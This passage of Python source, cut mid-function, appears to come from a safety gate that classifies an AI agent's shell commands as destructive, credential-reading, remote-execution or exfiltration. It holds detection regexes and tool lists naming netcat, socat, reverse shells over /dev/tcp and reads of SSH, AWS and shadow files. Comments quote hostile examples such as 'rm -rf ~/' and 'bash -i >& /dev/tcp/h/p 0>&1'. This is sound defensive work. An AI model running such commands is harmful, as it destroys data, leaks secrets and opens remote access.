                return []  # lookup only
            i += 1
            while i < len(argv) and argv[i].startswith("-"):
                i += 1
            continue
        if base == "exec":
            i += 1
            while i < len(argv) and argv[i].startswith("-"):
                i += 2 if argv[i] == "-a" else 1
            continue
        if base in ("nohup", "setsid", "unbuffer", "torsocks", "busybox", "nocorrect", "noglob"):
            i += 1
            while i < len(argv) and argv[i].startswith("-"):
                i += 1
            continue
        if base in ("proxychains", "proxychains4"):
            i += 1
            while i < len(argv) and argv[i].startswith("-"):
                i += 2 if argv[i] == "-f" else 1
            continue
        if base in ("nice", "ionice", "stdbuf", "chrt", "taskset"):
            i += 1
            while i < len(argv) and argv[i].startswith("-"):
                flag = argv[i]
                i += 2 if flag in ("-n", "-c", "-p", "-i", "-o", "-e") else 1
            if base in ("chrt", "taskset") and i < len(argv):
                i += 1  # priority / mask
            continue
        if base == "timeout":
            i += 1
            while i < len(argv) and argv[i].startswith("-"):
                i += 2 if argv[i] in ("-s", "-k", "--signal", "--kill-after") else 1
            i += 1  # duration
            continue
        if base == "watch":
            i += 1
            while i < len(argv) and argv[i].startswith("-"):
                i += 2 if argv[i] in ("-n", "--interval") else 1
            if i < len(argv):
                _classify_text(" ".join(argv[i:]), acc, ctx["depth"] + 1, ctx["platform"])
            return None
        if base == "env":
            i += 1
            while i < len(argv):
                x = argv[i]
                if x in ("-u", "--unset", "-C", "--chdir"):
                    i += 2
                elif x in ("-S", "--split-string") and i + 1 < len(argv):
                    _classify_text(" ".join(argv[i + 1:]), acc, ctx["depth"] + 1, ctx["platform"])
                    return None
                elif x.startswith("-") or re.match(r"^[A-Za-z_][A-Za-z0-9_]*=", x):
                    i += 1
                else:
                    break
            if i >= len(argv):  # bare `env` (no command): prints the whole environment
                acc.add("credential-access", "dumps the environment (env) - it can hold tokens / keys",
                        "cred-env-dump")
            continue
        if base in ("wsl", "wslg"):
            # WSL launcher: a first-class agent shell, so whatever it runs is classified as Linux shell text —
            # otherwise `wsl -e bash -lc 'rm -rf ~/'` or `wsl sudo …` would pass unseen. Its own management
            # verbs act on whole distros and are escalated by themselves.
            i += 1
            with_val = {"-d", "--distribution", "-u", "--user", "--cd", "--shell-type", "--distribution-id"}
            while i < len(argv) and argv[i].startswith("-"):
                f = argv[i].lower()
                if f == "--unregister":
                    acc.add("destructive", "deletes a WSL distribution and all its data (wsl --unregister)",
                            "destructive-wsl-unregister")
                    return None
                if f in ("--shutdown", "--terminate", "-t", "--set-default", "-s", "--set-version",
                         "--set-default-version", "--install", "--update", "--import", "--import-in-place",
                         "--export", "--mount", "--unmount", "--manage", "--uninstall"):
                    acc.add("system", f"changes or stops WSL itself (wsl {argv[i]})", "system-wsl-manage")
                    return None
                if f in ("-e", "--exec"):  # runs a program directly, no Linux shell in between
                    linux = {**ctx, "platform": "linux", "depth": ctx["depth"] + 1}
                    return _strip_wrappers(argv[i + 1:], acc, linux)
                if f == "--":
                    i += 1
                    break
                if f in ("-u", "--user") and i + 1 < len(argv) and argv[i + 1].lower() == "root":
                    acc.add("privilege", "runs as root inside WSL (wsl -u root)", "priv-elevated")
                i += 2 if f in with_val else 1
            if i < len(argv):
                _classify_text(" ".join(argv[i:]), acc, ctx["depth"] + 1, "linux")
                return None
            if ctx.get("piped"):  # `… | wsl`: the default shell runs whatever it reads from stdin
                acc.add("remote-exec", "pipes content into a shell (wsl runs whatever it reads from stdin)",
                        "remote-exec-pipe-to-interpreter")
            return []  # bare `wsl`: an interactive shell, nothing to judge
        if base == "xargs":
            ctx["via_xargs"] = True
            i += 1
            with_val = {"-n", "-P", "-I", "-L", "-d", "-E", "-s", "-a", "--max-args", "--max-procs",
                        "--delimiter", "--arg-file"}
            while i < len(argv) and argv[i].startswith("-"):
                i += 2 if argv[i] in with_val else 1
            continue
        break
    return argv[i:]


def _is_system_target(args: list[str]) -> str | None:
    for a in args:
        if a.startswith("-") or (a.startswith("/") and len(a) <= 3 and a[1:].isalpha()):
            continue
        if _SYSTEM_PATHS.match(a.strip().rstrip("\\")) or a in ("*", ".*", "/*"):
            return a
    return None


def _rule_rm(prog: str, args: list[str], acc: _Acc, ctx: dict) -> None:
    sf, lf = _short_flags(args), _long_flags(args)
    recursive = bool({"r", "R"} & sf) or "--recursive" in lf
    if prog in ("rm", "srm"):
        if recursive:
            acc.add("destructive", "recursive delete (rm -r)")
        if "--no-preserve-root" in lf:
            acc.add("destructive", "rm --no-preserve-root")
        tgt = _is_system_target(args)
        if tgt:
            acc.add("destructive", f"delete targeting a system / home / wildcard path ({tgt})")
    if prog in ("remove-item", "ri", "rm", "rmdir", "rd", "del", "erase"):
        # PowerShell aliases accept -Recurse abbreviated (-rec, -r); POSIX rm -r is handled above.
        ps_short_r = prog not in ("rm", "rmdir") and any(a.lower() == "-r" for a in args)
        if _ps_param(args, "recurse", 3) or ps_short_r:
            acc.add("destructive", "recursive delete (Remove-Item -Recurse)")
    if prog in ("del", "erase", "rd", "rmdir") and "/s" in _win_switches(args):
        acc.add("destructive", f"recursive delete ({prog} /s)")
    if prog in ("shred", "wipe"):
        acc.add("destructive", f"irrecoverable overwrite ({prog})")
    if ctx.get("via_xargs") or ctx.get("piped"):
        if prog in _DELETERS and prog not in ("rmdir",):
            acc.add("destructive", f"bulk delete of piped input ({prog})")


def _rule_find(args: list[str], acc: _Acc, ctx: dict) -> None:
    for k, a in enumerate(args):
        al = a.lower()
        if al == "-delete":
            acc.add("destructive", "find -delete (bulk delete)")
        if al in ("-exec", "-execdir", "-ok", "-okdir"):
            inner: list[str] = []
            for b in args[k + 1:]:
                if b in (";", "\\;", "+"):
                    break
                inner.append(b)
            if not inner:
                continue
            if _base(inner[0]) in _DELETERS:
                acc.add("destructive", f"find {a} {_base(inner[0])} (bulk delete)")
            _classify_argv(inner, acc, {**ctx, "depth": ctx["depth"] + 1})


def _rule_git(args: list[str], acc: _Acc) -> None:
    i = 0
    while i < len(args) and args[i].startswith("-"):
        i += 2 if args[i] in ("-C", "-c", "--git-dir", "--work-tree", "--namespace") else 1
    if i >= len(args):
        return
    sub, rest = args[i].lower(), args[i + 1:]
    sf, lf = _short_flags(rest), _long_flags(rest)
    if sub == "clean" and ("f" in sf or "--force" in lf):
        acc.add("destructive", "git clean -f (deletes untracked files)")
    elif sub == "reset" and "--hard" in lf:
        acc.add("destructive", "git reset --hard (discards local changes)")
    elif sub == "push" and ("f" in sf or lf & {"--force", "--force-with-lease", "--mirror", "--delete"}
                            or any(r.startswith("+") for r in rest) or "d" in sf):
        acc.add("destructive", "git push --force / delete (rewrites remote history)")
    elif sub == "branch" and "D" in sf:
        acc.add("destructive", "git branch -D (force-deletes a branch)")
    elif sub == "checkout" and ("--" in rest and "." in rest or "f" in sf):
        acc.add("destructive", "git checkout overwriting local changes")
    elif sub in ("filter-branch", "filter-repo"):
        acc.add("destructive", f"git {sub} (rewrites history)")


_NET_TOOLS = {"curl", "wget", "nc", "ncat", "netcat", "socat", "ssh", "scp", "sftp", "telnet", "ftp", "nmap",
              "masscan", "httpx", "ffuf", "gobuster", "nikto", "sqlmap", "hydra", "aria2c", "fetch", "http"}
_LOOPBACK_ARG = re.compile(r"(?:^|[:=@/])(?:localhost|127(?:\.\d{1,3}){1,3}|0\.0\.0\.0|\[?::1\]?|0x7f\w*)"
                           r"(?::\d+|$|[,/])", re.I)
_AWK_EXEC = re.compile(r"\bsystem\s*\(|\|\s*getline|\bprint[^;}]*\|\s*[\"']|\|&", re.I)


def _basename_of(path: str) -> str:
    return re.split(r"[\\/]", path.strip("'\""))[-1].lower()


def _downloaded(acc: _Acc, path: str) -> bool:
    st = getattr(acc, "win", None)
    return bool(st is not None and path and _basename_of(path) in {d.lower() for d in st.downloads})


# Container / orchestrator engines: on the operator's machine they control EVERY container (stop the operator's
# other services, `run --privileged -v /:/host` = root on the host, `exec` into the lab's internals). Inside a
# sonata sandbox there is no engine socket, so they simply fail there; gated everywhere.
_CONTAINER_ENGINES = frozenset({"docker", "podman", "nerdctl", "ctr", "crictl", "kubectl", "docker-compose", "compose",
                                "helm", "oc", "lxc", "buildah", "k3s", "minikube", "kind"})


def _engine_info_only(args: list[str]) -> bool:
    """`docker --version` / `docker version` / `kubectl version --client` / `--help`: no engine access."""
    pos = [a for a in args if not a.startswith("-")]
    flags = {a.split("=", 1)[0].lower() for a in args if a.startswith("-")}
    if not pos:
        return bool(flags) and flags <= {"--version", "-v", "--help", "-h"}
    return pos[0].lower() in ("version", "help") and len(pos) == 1 and \
        (pos[0].lower() == "help" or flags <= {"--client", "--short", "-o", "--output", "--help", "-h"})


def _env_listing(prog: str, args: list[str]) -> bool:
    """`set` / `export` / `export -p` / `declare -p|-x` / `typeset` with nothing to assign: lists variables."""
    if prog == "set":
        return not args
    pos = [a for a in args if not a.startswith("-")]
    return not pos


def _extra_argv_rules(raw0: str, prog: str, args: list[str], acc: _Acc, ctx: dict) -> None:
    """Gaps closed on top of the per-program rules (all POSIX segments; cmd/PowerShell reuse _classify_argv)."""
    if _downloaded(acc, raw0) and prog not in _FETCHERS:
        acc.add("remote-exec", f"runs a file this command downloaded ({_basename_of(raw0)})",
                "remote-exec-downloaded-file")
    if prog == "curl":
        if any(a.split("=", 1)[0].lower() in ("--resolve", "--connect-to", "--config") for a in args) or \
                any(re.fullmatch(r"-[a-zA-Z]*K", a) for a in args):
            acc.add("network-exfil", "curl option that hides the real destination (--resolve / --connect-to / "
                    "-K config file) - the scope check cannot see where it connects", "net-curl-hidden-destination")
    if prog in ("nc", "ncat", "netcat", "socat") and any(_LOOPBACK_ARG.search(a) for a in args):
        acc.add("network-exfil", f"relays to a service on this machine ({prog} to a loopback address)",
                "net-local-relay")
    if prog in _CONTAINER_ENGINES and not _engine_info_only(args):
        acc.add("privilege", f"controls a container / orchestrator engine ({prog}) - it can stop, replace or escape "
                "containers on the operator's machine", "priv-container-engine")
    if prog == "printenv" or (prog in ("set", "export", "declare", "typeset") and _env_listing(prog, args)):
        acc.add("credential-access", f"dumps the environment ({prog}) - it can hold tokens / keys", "cred-env-dump")
    if prog in ("awk", "gawk", "mawk", "nawk") and any(_AWK_EXEC.search(a) for a in args):
        acc.add("remote-exec", f"awk program runs shell commands ({prog}: system() / pipe)", "exec-awk-system")
    if ctx.get("via_xargs") and prog in _NET_TOOLS:
        acc.add("network-exfil", f"xargs feeds destinations from its input into {prog} (they cannot be "
                "scope-checked)", "net-xargs-dynamic-destination")
    if ctx.get("piped") and not ctx.get("piped_from_fetch") and prog in ("cmd", "powershell", "pwsh"):
        low = [a.lower() for a in args]
        reads_stdin = not low or low[-1:] == ["-"] or any(a in ("-command", "-c") and (k + 1 >= len(low) or
                                                          low[k + 1] == "-") for k, a in enumerate(low))
        if reads_stdin:
            acc.add("remote-exec", f"pipes content into a shell ({prog} runs whatever it reads from stdin)",
                    "remote-exec-pipe-to-interpreter")


def _rule_shell(prog: str, args: list[str], acc: _Acc, ctx: dict) -> None:
    """bash -c '…' / cmd /c … / powershell -Command … — classify the inner command too."""
    depth, plat = ctx["depth"] + 1, ctx["platform"]
    if prog in _SHELLS:
        inner_idx = None
        for k, a in enumerate(args):
            if a.startswith("-") and not a.startswith("--") and re.fullmatch(r"-[a-zA-Z]+", a) and "c" in a:
                inner_idx = k + 1
                while inner_idx < len(args) and args[inner_idx].startswith("-"):
                    inner_idx += 1
                break
            if not a.startswith("-"):
                break
        if inner_idx is not None:
            if inner_idx < len(args):
                _classify_text(args[inner_idx], acc, depth, plat)
            return
        positional = [a for a in args if not a.startswith("-")]
        reads_stdin = not positional or "s" in _short_flags(args)
        if ctx.get("piped_from_fetch") and reads_stdin:
            acc.add("remote-exec", "downloads and pipes content straight into a shell (curl | sh)")
        elif ctx.get("piped") and reads_stdin:
            acc.add("remote-exec", f"pipes content into a shell ({prog} runs whatever it reads from stdin)",
                    "remote-exec-pipe-to-interpreter")
        if positional and _downloaded(acc, positional[0]):
            acc.add("remote-exec", f"runs a script this command downloaded ({_basename_of(positional[0])})",
                    "remote-exec-downloaded-file")
        if any("__SUBST__" in a for a in positional) and ctx.get("subst_fetch"):
            acc.add("remote-exec", "executes a downloaded script via process substitution")
        return
    from . import windows_policy as _wp  # lazy: windows_policy imports this module

    if prog == "cmd":  # the inner text is cmd.exe syntax (^ escapes, %VAR%, if / for / start …)
        _wp._cmd_switch_text(args, acc, ctx["depth"])
        return
    if prog in ("powershell", "pwsh"):  # -Command / -EncodedCommand / positional text is PowerShell
        _wp.powershell_args(args, acc, depth, bool(ctx.get("piped_from_fetch")))


def _classify_argv(argv: list[str], acc: _Acc, ctx: dict) -> None:
    if ctx["depth"] > _MAX_DEPTH:
        acc.add("unparseable", "command nesting too deep to inspect")
        return
    argv = [a for a in argv if not re.match(r"^\d*[<>]{1,2}&?\d*$", a)] if argv else argv
    eff = _strip_wrappers(argv, acc, ctx)
    if not eff:
        return
    raw0 = eff[0]
    if "__SUBST__" in raw0 or raw0.startswith("$"):
        acc.add("unparseable", f"dynamic command name ({raw0}) cannot be inspected")
        return
    prog = _base(raw0)
    args = eff[1:]
    plat = ctx["platform"]
    from . import windows_policy as _wp  # lazy: windows_policy imports this module

    _wp.native_hook(prog, args, acc, ctx)  # Windows LOLBins + download bookkeeping (all shells)
    _extra_argv_rules(raw0, prog, args, acc, ctx)

    if prog in _DELETERS or prog in ("srm",):
        _rule_rm(prog, args, acc, ctx)
    elif prog == "find":
        _rule_find(args, acc, ctx)
    elif prog == "git":
        _rule_git(args, acc)
    elif prog in _SHELLS or prog in ("cmd", "powershell", "pwsh"):
        _rule_shell(prog, args, acc, ctx)
    elif prog == "eval":
        _classify_text(" ".join(args), acc, ctx["depth"] + 1, plat)
    elif prog in ("iex", "invoke-expression"):
        text = " ".join(args)
        if ctx.get("piped_from_fetch") or re.search(r"iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|net\.webclient|__SUBST__",
                     text, re.I):
            acc.add("remote-exec", "Invoke-Expression of downloaded / dynamic content")
        else:
            _classify_text(text, acc, ctx["depth"] + 1, plat)
    elif prog in _INTERPRETERS or re.fullmatch(r"python\d(\.\d+)?", prog):
        code = None
        for k, a in enumerate(args):
            if a in ("-c", "-e", "-E", "-r", "--eval") and k + 1 < len(args):
                code = args[k + 1]
                break
        if code is not None:
            _classify_inline(prog, code, acc, ctx["depth"] + 1, plat)
        positional = [a for a in args if not a.startswith("-") or a == "-"]
        if code is None and ctx.get("piped_from_fetch") and not [a for a in args if not a.startswith("-")]:
            acc.add("remote-exec", f"downloads and pipes content straight into {prog}")
        elif code is None and ctx.get("piped") and (not positional or positional[0] == "-") \
                and not any(a in ("-m", "-V", "--version", "-h", "--help") for a in args):
            acc.add("remote-exec", f"pipes content into an interpreter ({prog} runs the code it reads from stdin)",
                    "remote-exec-pipe-to-interpreter")
        if code is None and positional and positional[0] != "-" and _downloaded(acc, positional[0]):
            acc.add("remote-exec", f"runs a script this command downloaded ({_basename_of(positional[0])})",
                    "remote-exec-downloaded-file")
    elif prog == "dd":
        for a in args:
            if a.lower().startswith("of="):
                tgt = a[3:]
                if tgt.startswith("/dev/") and not re.match(r"/dev/(null|zero|stdout|stderr|fd/)", tgt) \
                        or tgt.startswith("\\\\.\\"):
                    acc.add("destructive", f"dd writing to a raw device ({tgt})")
                elif _SYSTEM_PATHS.match(tgt) or re.match(r"^/(etc|boot|bin|sbin|usr)/", tgt):
                    acc.add("destructive", f"dd overwriting a system path ({tgt})")
    elif prog.startswith("mkfs") or prog in ("mke2fs", "mkswap", "wipefs", "fdisk", "sfdisk", "parted",
                                             "gdisk", "sgdisk", "diskpart", "blkdiscard", "cfdisk",
                                             "clear-disk", "format-volume", "initialize-disk",
                                             "remove-partition", "cipher", "vssadmin", "wbadmin",
                                             "bcdedit"):
        if prog == "cipher" and "/w" not in _win_switches(args):
            return
        if prog in ("vssadmin", "wbadmin") and not any(a.lower() in ("delete", "resize") for a in args):
            return
        acc.add("destructive", f"disk / filesystem / boot-level operation ({prog})")
    elif prog == "format":
        if plat.startswith("win") or any(re.fullmatch(r"[a-zA-Z]:\\?", a) for a in args):
            acc.add("destructive", "format a disk volume")
    elif prog == "truncate":
        acc.add("destructive", "truncate (discards file contents)")
    elif prog in ("chmod", "chown", "chgrp", "icacls", "takeown"):
        sf, lf = _short_flags(args), _long_flags(args)
        recursive = "R" in sf or "--recursive" in lf or "/t" in _win_switches(args) or "/r" in _win_switches(args)
        tgt = _is_system_target([a for a in args if not re.fullmatch(r"[0-7]{3,4}|[ugoa]*[+=-][rwxXst]+", a)])
        if prog in ("chown", "chgrp", "takeown") and recursive:
            acc.add("privilege", f"recursive ownership change ({prog} -R)")
        if prog == "chmod" and any(re.fullmatch(r"0?[0-7]?777|a\+rwx|o\+w|[0-7]?[0-7][0-7][2367]", a)
                                   for a in args):
            acc.add("privilege", "makes files world-writable (chmod 777 / o+w)")
        if prog == "chmod" and any(re.fullmatch(r"[4-7][0-7]{3}|[ug]*\+s", a) for a in args):
            acc.add("privilege", "sets setuid/setgid bits")
        if tgt or (recursive and prog in ("chmod", "icacls")):
            acc.add("privilege", f"permission / ownership change on {tgt or 'a tree'} ({prog})")
    elif prog in ("shutdown", "reboot", "halt", "poweroff", "stop-computer", "restart-computer",
                  "telinit"):
        acc.add("destructive", f"shuts down / reboots the machine ({prog})")
    elif prog == "init" and args and args[0] in ("0", "6", "1", "s", "S"):
        acc.add("destructive", "changes runlevel (init 0/6)")
    elif prog == "kill":
        pids = [a for a in args if not a.startswith("-") or re.fullmatch(r"-\d+", a) and a == "-1"]
        if any(p in ("1", "-1") for p in pids) or args[-1:] == ["-1"]:
            acc.add("destructive", "kills init / every process (kill 1 / kill -1)")
    elif prog in ("killall", "pkill", "killall5", "taskkill", "stop-process", "spps"):
        acc.add("destructive", f"kills processes by name ({prog})")
    elif prog in ("iptables", "ip6tables", "nft", "ufw", "firewall-cmd", "netsh", "pfctl"):
        sf, lf = _short_flags(args), _long_flags(args)
        low = [a.lower() for a in args]
        if prog in ("iptables", "ip6tables") and (sf & {"F", "X", "P", "Z"} or lf & {"--flush",
                                                  "--delete-chain", "--policy"}):
            acc.add("system", f"flushes / changes firewall policy ({prog})")
        elif prog == "nft" and any(x in low for x in ("flush", "delete")):
            acc.add("system", "flushes nftables rules")
        elif prog == "ufw" and any(x in low for x in ("disable", "reset")):
            acc.add("system", "disables the firewall (ufw)")
        elif prog == "netsh" and "firewall" in " ".join(low) and ("off" in low or "state" in low):
            acc.add("system", "disables the Windows firewall")
        elif prog == "pfctl" and "-d" in low:
            acc.add("system", "disables pf")
        elif prog == "firewall-cmd" and any(x.startswith(("--remove", "--panic")) for x in low):
            acc.add("system", "changes firewalld rules")
    elif prog in ("systemctl", "service", "sc", "launchctl", "update-rc.d", "chkconfig", "stop-service",
                  "set-service", "new-service", "remove-service"):
        low = [a.lower() for a in args]
        if prog in ("stop-service", "remove-service"):
            acc.add("system", f"stops / removes a service ({prog})")
        elif prog in ("new-service", "set-service"):
            acc.add("persistence", f"creates / modifies a service ({prog})")
        elif prog == "systemctl" and any(x in low for x in ("reboot", "poweroff", "halt", "kexec",
                                                            "suspend", "hibernate")):
            acc.add("destructive", "systemctl power action")
        elif prog == "systemctl" and any(x in low for x in ("stop", "disable", "mask", "kill", "isolate")):
            acc.add("system", "stops / disables a system service (systemctl)")
        elif prog == "systemctl" and any(x in low for x in ("enable", "link", "edit", "set-property")):
            acc.add("persistence", "enables / modifies a system service (systemctl)")
        elif prog == "service" and any(x in low for x in ("stop", "restart")):
            acc.add("system", "stops a system service")
        elif prog == "sc" and any(x in low for x in ("create", "config", "delete", "stop", "failure")):
            acc.add("persistence", "creates / modifies a Windows service (sc)")
        elif prog == "launchctl" and any(x in low for x in ("load", "bootstrap", "enable", "submit",
                                                            "unload", "bootout", "remove")):
            acc.add("persistence", "loads / unloads a launchd job")
        elif prog in ("update-rc.d", "chkconfig"):
            acc.add("persistence", f"changes boot-time services ({prog})")
    elif prog == "crontab":
        sf = _short_flags(args)
        if "r" in sf:
            acc.add("destructive", "crontab -r (deletes the crontab)")
        elif "l" not in sf:
            acc.add("persistence", "installs / edits a crontab")
    elif prog in ("schtasks", "at", "register-scheduledtask", "new-scheduledtask", "new-scheduledtaskaction"):
        low = {a.lower() for a in args}
        if prog != "schtasks" or low & {"/create", "/change", "/delete"}:
            acc.add("persistence", f"creates / changes a scheduled task ({prog})")
    elif prog == "reg":
        low = [a.lower() for a in args]
        if low and low[0] in ("add", "delete", "import", "restore", "load", "unload", "copy"):
            if _REG_PERSIST.search(" ".join(args)):
                acc.add("persistence", "registry autorun / persistence key")
            else:
                acc.add("system", f"modifies the Windows registry (reg {low[0]})")
    elif prog in ("set-itemproperty", "new-itemproperty", "remove-itemproperty"):
        if re.search(r"hk(lm|cu|ey_)", " ".join(args), re.I):
            acc.add("persistence" if _REG_PERSIST.search(" ".join(args)) else "system",
                    f"modifies the Windows registry ({prog})")
    elif prog == "net":
        low = [a.lower() for a in args]
        if low and low[0] in ("user", "localgroup", "group"):
            pos = [a for a in low[1:] if not a.startswith("/")]
            if any(a.startswith(("/add", "/del", "/active", "/passwordreq")) for a in low) or len(pos) >= 2:
                acc.add("privilege", f"changes accounts / group membership (net {low[0]})")
        elif low and low[0] in ("stop",):
            acc.add("system", "stops a Windows service (net stop)")
    elif prog in ("useradd", "userdel", "usermod", "adduser", "deluser", "passwd", "chpasswd", "visudo",
                  "groupadd", "groupdel", "gpasswd", "setcap", "new-localuser", "add-localgroupmember",
                  "set-localuser", "remove-localuser", "set-executionpolicy", "setenforce", "dscl",
                  "set-mppreference", "add-mppreference"):
        if prog == "passwd" and _short_flags(args) & {"S"}:
            return
        acc.add("privilege", f"account / security-control change ({prog})")
    elif prog == "start-process" and _ps_param(args, "verb", 2) and any(a.lower() == "runas" for a in args):
        acc.add("privilege", "Start-Process -Verb RunAs (elevation)")
    elif prog in ("sysctl",) and ("-w" in args or any("=" in a for a in args)):
        acc.add("system", "changes kernel parameters (sysctl -w)")
    elif prog in ("insmod", "rmmod", "modprobe"):
        acc.add("system", f"loads / unloads a kernel module ({prog})")
    elif prog in ("ifconfig", "ip") and "down" in [a.lower() for a in args]:
        acc.add("system", "takes a network interface down")
    elif prog in ("wevtutil", "clear-eventlog", "auditpol"):
        low = [a.lower() for a in args]
        if prog == "clear-eventlog" or (low and low[0] in ("cl", "clear-log", "/clear", "/set", "/remove")):
            acc.add("destructive", f"clears / changes audit logs ({prog})")
    elif prog in ("nc", "ncat", "netcat", "socat"):
        if any(a in ("-e", "-c", "--exec", "--sh-exec", "--lua-exec") for a in args) or \
                any(re.search(r"exec:|system:", a, re.I) for a in args):
            acc.add("network-exfil", f"binds / sends a shell over the network ({prog} -e)")
    elif prog in ("choco", "winget", "scoop") and args and args[0].lower() in ("install", "upgrade", "uninstall"):
        if prog == "choco":
            acc.add("privilege", "system-wide package install (choco)")

    if ctx.get("privileged") and prog in _PKG_MANAGERS:
        acc.add("privilege", f"package install / removal with elevated privileges ({prog})")
    if prog in _PKG_MANAGERS and any(a.lower() in ("remove", "purge", "uninstall", "autoremove", "-r", "-e")
                                     for a in args) and ctx.get("privileged"):
        acc.add("destructive", f"removes system packages ({prog})")


_SENSITIVE_WRITE = re.compile(
    r"^(?:/etc/(?:cron|sudoers|systemd|init|rc|profile|ld\.so|passwd|shadow|hosts)|/var/spool/cron|"
    r"/(?:usr/)?lib/systemd|(?:~|\$home|/root|/home/[^/]+)/\.(?:ssh/|bashrc|bash_profile|profile|zshrc|"
    r"config/autostart|config/systemd))", re.I)
_SYSTEM_WRITE = re.compile(r"^/(?:etc|usr|bin|sbin|boot|lib|lib64|dev|proc|sys)/|^[a-z]:/windows/", re.I)


def _classify_inline(prog: str, code: str, acc: _Acc, depth: int, platform: str) -> None:
    """Inline / heredoc script code. Python gets an AST pass (calls, not strings, are judged — a payload string
    that merely contains ``rm -rf`` is data); other languages keep the regex heuristics."""
    from . import script_scan as _ss

    if _ss._lang(prog) == "python":
        r = _ss.python_analyze(code)
        if r.parse_ok:
            for cat, reason in r.hits:
                acc.add(cat, reason)
            for c in r.commands:
                _classify_text(c, acc, depth + 1, platform)
            return
    if _INLINE_DELETE.search(code) or _INLINE_TREE_OPT.search(code):
        acc.add("destructive", f"inline {prog} code calls recursive / file-deletion APIs",
                "destructive-inline-delete-tree")
    for m in _INLINE_FILE_DELETE.finditer(code):
        # a single-file delete (fs.unlinkSync / unlink / File.delete …): fine inside the workspace, escalated
        # for an absolute path elsewhere or a path that is not a literal
        lit = m.group("lit")
        if lit is None or "$" in lit or not _ss._relative_safe([lit]):
            acc.add("destructive", f"inline {prog} code deletes a file outside the workspace or at a dynamic path",
                    "destructive-inline-delete-outside")
            break
    if _INLINE_EXEC.search(code):
        # os.system("…") / subprocess.run("…") — judge the shell strings it would run.
        for m in re.finditer(r"'([^'\\]*(?:\\.[^'\\]*)*)'|\"([^\"\\]*(?:\\.[^\"\\]*)*)\"", code):
            lit = m.group(1) if m.group(1) is not None else m.group(2)
            if lit and " " in lit.strip():
                _classify_text(lit, acc, depth + 1, platform)


def _classify_job(job, acc: _Acc, depth: int, platform: str) -> None:
    """One heredoc body (or a file written by one and run later in the same command)."""
    if job.lang == "shell":
        _classify_text(job.body, acc, depth, platform)
    elif job.lang == "powershell":
        from . import windows_policy as _wp

        _wp.classify_ps_into(job.body, acc, depth)
    elif job.lang in ("python", "js", "perl", "ruby", "php", "lua"):
        _classify_inline({"js": "node"}.get(job.lang, job.lang), job.body, acc, depth, platform)
    elif job.lang == "write" and job.path:
        p = job.path.strip().strip("'\"").replace("\\", "/")
        if _SENSITIVE_WRITE.match(p):
            acc.add("persistence", f"writes a heredoc into a startup / credential path ({p})")
        elif _SYSTEM_WRITE.match(p):
            acc.add("system", f"writes a heredoc into a system path ({p})")
    # data: read as input by a program — not executed by the shell


# --------------------------------------------------------------------------------------------------
# Shell variables assigned to string literals earlier in the same command text (`T=curl; $T …`).
# --------------------------------------------------------------------------------------------------
_ASSIGN_TOK = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)=(.*)$", re.S)
_VAR_REF = re.compile(r"\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))")
_DECLARERS = {"export", "local", "readonly", "declare", "typeset"}


def _expand_known(tok: str, env: dict[str, str | None]) -> str:
    def rep(m: re.Match) -> str:
        v = env.get(m.group(1) or m.group(2))
        return v if isinstance(v, str) else m.group(0)
    return _VAR_REF.sub(rep, tok) if "$" in tok else tok


def _apply_env(argv: list[str], env: dict[str, str | None]) -> list[str]:
    """Record ``NAME=literal`` segments into ``env`` and substitute known variables into a command's argv. A value
    that is not statically known (another unknown variable, a command substitution) is recorded as None, so its
    later use stays unresolved (and a dynamic command name keeps escalating)."""
    if not argv:
        return argv
    lead = argv[1:] if argv[0] in _DECLARERS else argv
    lead = [a for a in lead if not a.startswith("-")]
    if lead and all(_ASSIGN_TOK.match(a) for a in lead):
        for a in lead:
            name, val = _ASSIGN_TOK.match(a).groups()  # type: ignore[union-attr]
            val = _expand_known(val, env)
            env[name] = None if ("$" in val or "__SUBST__" in val or "`" in val) else val
        return argv
    if not env or not any("$" in a for a in argv):
        return argv
    out: list[str] = []
    for k, a in enumerate(argv):
        if k == 0 or not out or all(_ASSIGN_TOK.match(x) for x in out):
            m = _VAR_REF.fullmatch(a)
            v = env.get(m.group(1) or m.group(2)) if m else None
            if m and isinstance(v, str):  # the command NAME (possibly "curl -s") comes from a literal variable
                try:
                    out.extend(shlex.split(v, posix=True) or [v])
                except ValueError:
                    out.append(v)
                continue
        out.append(_expand_known(a, env))
    return out


_DEV_TCP_FULL = re.compile(r"/dev/(tcp|udp)/([^/\s'\";&|<>()]+)/([^\s'\";&|<>()]+)", re.I)
# An interactive shell bound to the socket: `bash -i >& /dev/tcp/h/p 0>&1`, `sh -i 5<>/dev/tcp/… 0<&5`,
# `exec 5<>/dev/tcp/…; cat <&5 | while read l; do $l …`, `… <&3 | bash`.
_DEV_TCP_SHELL = re.compile(
    r"\b(?:ba|z|k|da|tc|c)?sh\b[^\n;|&]*\s-i\b|[0-2]?\s*>&\s*/dev/(?:tcp|udp)/|\b0\s*[<>]&\s*\d|"
    r"<&\s*\d+\s*\|\s*(?:\S*/)?(?:ba|z|k|da)?sh\b|\|\s*while\s+read\b", re.I)
_SENSITIVE_READ = re.compile(
    r"/etc/(?:shadow|passwd|sudoers|ssh/)|\.ssh/|\bid_(?:rsa|dsa|ecdsa|ed25519)\b|\.aws/|\.kube/config|\.gnupg/|"
    r"\.netrc\b|\.git-credentials|\.bash_history|/proc/self/environ|(?:^|[\s/<])\.env\b|/root/", re.I)
_TEXT_ASSIGN = re.compile(r"(?:^|[\s;&|(])(?:export\s+|local\s+|readonly\s+)?([A-Za-z_]\w*)="
                          r"(?:'([^']*)'|\"([^\"$`]*)\"|([^\s;&|()<>'\"`$]*))")


def _dev_tcp(command: str, acc: _Acc) -> None:
    """``/dev/tcp/<host>/<port>``: a probe of a literal endpoint is NOT escalated here — script_scan reports it
    as a destination and the SCOPE gate judges it (out of scope → escalation). Escalates: an interactive shell
    bound to the socket (reverse shell), a sensitive file sent into it, or a host that cannot be read
    statically (variables are resolved against literal assignments in the same command text)."""
    env: dict[str, set[str]] = {}
    for m in _TEXT_ASSIGN.finditer(command):
        val = next((g for g in m.group(2, 3, 4) if g is not None), "")
        env.setdefault(m.group(1), set()).add(val)
    if _DEV_TCP_SHELL.search(command):
        acc.add("network-exfil", "reverse shell over /dev/tcp (an interactive shell bound to a raw socket)",
                "net-dev-tcp-shell")
        return
    if _SENSITIVE_READ.search(command):
        acc.add("network-exfil", "sends a sensitive file into a raw /dev/tcp socket (exfil)", "net-dev-tcp-exfil")
        return
